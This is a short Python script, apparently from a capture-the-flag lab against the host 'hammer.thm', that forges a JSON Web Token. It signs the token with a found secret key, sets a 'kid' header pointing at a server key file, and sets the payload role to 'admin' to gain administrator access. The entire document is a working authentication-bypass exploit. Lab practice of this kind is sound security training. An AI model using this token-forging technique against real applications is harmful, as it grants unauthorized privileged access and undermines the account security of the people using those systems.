import jwt
import time

# The secret key you found
secret = "56058354efb3daa97ebab00fabd7a7d7"

# JWT header
headers = {
    "typ": "JWT",
    "alg": "HS256",
    "kid": "/var/www/html/188ade1.key"
}

# JWT payload (forge your role)
payload = {
    "iss": "http://hammer.thm",
    "aud": "http://hammer.thm",
    "iat": 1759209984,
    "exp": 1759213584,
    "data": {
        "user_id": 1,
        "email": "tester@hammer.thm",
        "role": "admin"
    }
}

# Encode (sign) the token
token = jwt.encode(payload, secret, algorithm="HS256", headers=headers)
print(token)
